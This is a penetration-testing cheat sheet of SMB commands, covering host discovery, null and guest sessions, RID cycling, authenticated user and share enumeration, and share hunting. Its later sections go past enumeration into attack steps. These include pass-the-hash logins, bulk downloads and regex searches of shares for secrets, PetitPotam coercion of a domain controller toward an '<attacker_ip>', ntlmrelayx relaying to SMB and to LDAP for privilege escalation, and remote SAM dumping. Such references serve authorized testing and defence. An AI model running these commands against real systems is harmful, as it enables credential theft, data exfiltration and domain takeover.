---
title: "SMB Enumeration Cheat Sheet: Shares, Users and Signing Checks"
description: >-
  SMB enumeration commands for service discovery, guest access, shares, users, RID cycling, signing, relay conditions and authenticated file access.
icon: folder-open
layout:
  width: default
  title:
    visible: true
  description:
    visible: true
  tableOfContents:
    visible: true
  outline:
    visible: true
  pagination:
    visible: true
  metadata:
    visible: true
  tags:
    visible: true
  actions:
    visible: true
  anchors:
    visible: true
---

# SMB Enumeration Cheat Sheet: Shares, Users and Signing Checks

{% hint style="info" %}
**What is SMB Enumeration?**

SMB enumeration maps Windows or Samba file services, available shares and access boundaries. Anonymous sessions, authenticated sessions and server-side permissions can expose different results; a share name alone does not prove that its files are readable.
{% endhint %}

Replace the example IP and domain with the server under review. Authenticated commands prompt for a password instead of embedding it in shell history.

<details open>

<summary>Discovery &amp; Version</summary>

{% code title="Find live SMB hosts across a subnet (NetBIOS 139, direct-host 445)" overflow="wrap" %}
```bash
nmap -p 139,445 --open -oG smb.gnmap 10.10.10.0/24
```
{% endcode %}

{% code title="SMBv1 enabled = potential EternalBlue / coercion target" overflow="wrap" %}
```bash
nmap -p445 --script smb-protocols 10.10.10.10
```
{% endcode %}

{% code title="Reveals NetBIOS name and domain without auth" overflow="wrap" %}
```bash
nmap -p445 --script smb-os-discovery 10.10.10.10
```
{% endcode %}

{% code title="Check message signing — &#x27;signing not required&#x27; enables NTLM relay" overflow="wrap" %}
```bash
nmap -p445 --script smb-security-mode,smb2-security-mode 10.10.10.10
```
{% endcode %}

{% code title="One line gives you the whole subnet&#x27;s SMB posture" overflow="wrap" %}
```bash
nxc smb 10.10.10.0/24
```
{% endcode %}

{% code title="Build a list of hosts where SMB signing is disabled (relay-ready)" overflow="wrap" %}
```bash
crackmapexec smb 10.10.10.10 --gen-relay-list relay_targets.txt
```
{% endcode %}

{% code title="NetBIOS name scan — hostnames, MAC, and logged-on user where exposed" overflow="wrap" %}
```text
nbtscan -r 10.10.10.0/24
```
{% endcode %}

{% code title="Force SMBv1 negotiation when modern client refuses to talk to legacy hosts" overflow="wrap" %}
```bash
smbclient -L //10.10.10.10 -N --option='client min protocol=NT1'
```
{% endcode %}

</details>

<details open>

<summary>Null &amp; Guest Sessions</summary>

{% code title="-N = no password prompt; classic anonymous enumeration" overflow="wrap" %}
```bash
smbclient -L //10.10.10.10 -N
```
{% endcode %}

{% code title="Try the guest account with an empty password" overflow="wrap" %}
```bash
smbclient -L //10.10.10.10 -U 'guest%'
```
{% endcode %}

{% code title="NetExec null-session auth check — confirms anonymous logon is allowed" overflow="wrap" %}
```bash
nxc smb 10.10.10.10 -u '' -p ''
```
{% endcode %}

{% code title="Guest fallback test — many hosts map unknown users to guest on empty creds" overflow="wrap" %}
```bash
nxc smb 10.10.10.10 -u 'a' -p ''
```
{% endcode %}

{% code title="Open an anonymous RPC session for srvinfo / enumdomusers queries" overflow="wrap" %}
```bash
rpcclient -U '' -N 10.10.10.10
```
{% endcode %}

{% code title="Enumerate shares plus READ/WRITE permissions over a null session" overflow="wrap" %}
```bash
nxc smb 10.10.10.10 -u '' -p '' --shares
```
{% endcode %}

{% code title="Full anonymous sweep: OS, users, groups, shares, password policy, RID cycling" overflow="wrap" %}
```text
enum4linux-ng -A -u '' -p '' 10.10.10.10
```
{% endcode %}

{% code title="smbmap null session — quick share list with access flags (READ/WRITE/NO ACCESS)" overflow="wrap" %}
```text
smbmap -H 10.10.10.10 -u null -p ''
```
{% endcode %}

</details>

<details open>

<summary>Authenticated Enumeration</summary>

{% code title="Replaces the deprecated perl enum4linux; -A = all simple checks" overflow="wrap" %}
```text
enum4linux-ng -A -u user -p 'Password1' 10.10.10.10
```
{% endcode %}

{% code title="List shares with effective permissions for the authenticated user" overflow="wrap" %}
```bash
nxc smb 10.10.10.10 -u user -p 'Password1' --shares
```
{% endcode %}

{% code title="Dump domain users via SAMR (incl. badpwdcount — useful before spraying)" overflow="wrap" %}
```bash
nxc smb 10.10.10.10 -u user -p 'Password1' --users
```
{% endcode %}

{% code title="Enumerate domain groups and membership" overflow="wrap" %}
```bash
nxc smb 10.10.10.10 -u user -p 'Password1' --groups
```
{% endcode %}

{% code title="Pull password policy (lockout threshold, min length) to tune spraying" overflow="wrap" %}
```bash
nxc smb 10.10.10.10 -u user -p 'Password1' --pass-pol
```
{% endcode %}

{% code title="Show users with active sessions — map admins to boxes for lateral movement" overflow="wrap" %}
```bash
nxc smb 10.10.10.10 -u user -p 'Password1' --loggedon-users
```
{% endcode %}

{% code title="Pass-the-Hash authentication (NTLM hash instead of cleartext password)" overflow="wrap" %}
```bash
nxc smb 10.10.10.10 -u user -H <NThash> --shares
```
{% endcode %}

{% code title="Recursive share walk to depth 5 with permissions — fast WRITE-target hunting" overflow="wrap" %}
```text
smbmap -H 10.10.10.10 -u user -p 'Password1' -R --depth 5
```
{% endcode %}

</details>

<details open>

<summary>RID Cycling &amp; User Discovery</summary>

{% code title="Enumerate domain users over RPC when SAMR is anonymously accessible" overflow="wrap" %}
```bash
rpcclient -U '' -N 10.10.10.10 -c 'enumdomusers'
```
{% endcode %}

{% code title="List domain groups (note the RIDs to expand membership next)" overflow="wrap" %}
```bash
rpcclient -U '' -N 10.10.10.10 -c 'enumdomgroups'
```
{% endcode %}

{% code title="List members (RIDs) of a group — 0x200 (512) is Domain Admins" overflow="wrap" %}
```bash
rpcclient -U '' -N 10.10.10.10 -c 'querygroupmem 0x200'
```
{% endcode %}

{% code title="Detail a user by RID — 0x1f4 (500) is the built-in Administrator" overflow="wrap" %}
```bash
rpcclient -U '' -N 10.10.10.10 -c 'queryuser 0x1f4'
```
{% endcode %}

{% code title="Works through guest/null even when SAMR enumeration is restricted" overflow="wrap" %}
```bash
nxc smb 10.10.10.10 -u guest -p '' --rid-brute 10000
```
{% endcode %}

{% code title="impacket RID cycling via SID-to-name lookups (LSAT) over a null/guest session" overflow="wrap" %}
```text
lookupsid.py guest@10.10.10.10 -no-pass
```
{% endcode %}

{% code title="Retrieve the domain SID — prefix for hand-crafting RID lookups" overflow="wrap" %}
```bash
rpcclient -U '' -N 10.10.10.10 -c 'lsaquery'
```
{% endcode %}

{% code title="Read minimum password length and complexity policy over RPC" overflow="wrap" %}
```bash
rpcclient -U '' -N 10.10.10.10 -c 'getdompwinfo'
```
{% endcode %}

</details>

<details open>

<summary>Share Hunting &amp; File Access</summary>

{% code title="Interactive shell on a share — ls, cd, get, mget, prompt off, recurse on" overflow="wrap" %}
```bash
smbclient //10.10.10.10/Share -U 'user%Password1'
```
{% endcode %}

{% code title="Recursively list every file in a share non-interactively" overflow="wrap" %}
```bash
smbclient //10.10.10.10/Share -N -c 'recurse ON; ls'
```
{% endcode %}

{% code title="Bulk-download an entire share without per-file prompts" overflow="wrap" %}
```bash
smbclient //10.10.10.10/Share -N -c 'prompt OFF; recurse ON; mget *'
```
{% endcode %}

{% code title="Output lands in /tmp/nxc_hosted/ — grep it for configs, .kdbx, scripts" overflow="wrap" %}
```bash
nxc smb 10.10.10.10 -u user -p 'Password1' -M spider_plus
```
{% endcode %}

{% code title="Spider and auto-download matching files (filter via EXCLUDE_DIR / pattern opts)" overflow="wrap" %}
```bash
nxc smb 10.10.10.10 -u user -p 'Password1' -M spider_plus -o DOWNLOAD_FLAG=True
```
{% endcode %}

{% code title="Search shares and download files matching a regex (configs, secrets)" overflow="wrap" %}
```text
smbmap -H 10.10.10.10 -u user -p 'Password1' -A '\.(conf|ini|xml|txt)$'
```
{% endcode %}

{% code title="Grab a specific file off a share by path" overflow="wrap" %}
```text
smbmap -H 10.10.10.10 -u user -p 'Password1' --download 'Share\flag.txt'
```
{% endcode %}

{% code title="Mount the share locally so you can grep/find across it with native tools" overflow="wrap" %}
```text
mount -t cifs //10.10.10.10/Share /mnt/smb -o username=user,password=Password1
```
{% endcode %}

</details>

<details open>

<summary>Coercion, Relay &amp; Vuln Checks</summary>

{% code title="Check for EternalBlue (MS17-010) on SMBv1 hosts" overflow="wrap" %}
```bash
nmap -p445 --script smb-vuln-ms17-010 10.10.10.10
```
{% endcode %}

{% code title="Test a DC for Zerologon (CVE-2020-1472) — non-destructive check" overflow="wrap" %}
```bash
nxc smb 10.10.10.10 -u user -p 'Password1' -M zerologon
```
{% endcode %}

{% code title="Probe PetitPotam / PrinterBug / DFSCoerce coercion vectors across hosts" overflow="wrap" %}
```bash
nxc smb 10.10.10.0/24 -u user -p 'Password1' -M coerce_plus
```
{% endcode %}

{% code title="Coerce a DC into authenticating to your host (MS-EFSRPC) for relay" overflow="wrap" %}
```text
PetitPotam.py -u user -p 'Password1' -d domain.com <attacker_ip> <DC_ip>
```
{% endcode %}

{% code title="Relay coerced/captured NTLM auth to signing-disabled SMB targets" overflow="wrap" %}
```text
ntlmrelayx.py -tf relay_targets.txt -smb2support
```
{% endcode %}

{% code title="Relay machine auth to LDAP for RBCD-based privilege escalation" overflow="wrap" %}
```text
ntlmrelayx.py -t ldap://<DC_ip> --delegate-access -smb2support
```
{% endcode %}

{% code title="Remotely dump the local SAM database (requires local admin)" overflow="wrap" %}
```bash
nxc smb 10.10.10.10 -u user -p 'Password1' --sam
```
{% endcode %}

{% code title="List only shares you can read or write — fast triage on large estates" overflow="wrap" %}
```bash
nxc smb 10.10.10.10 -u user -p 'Password1' --shares --filter-shares READ WRITE
```
{% endcode %}

</details>
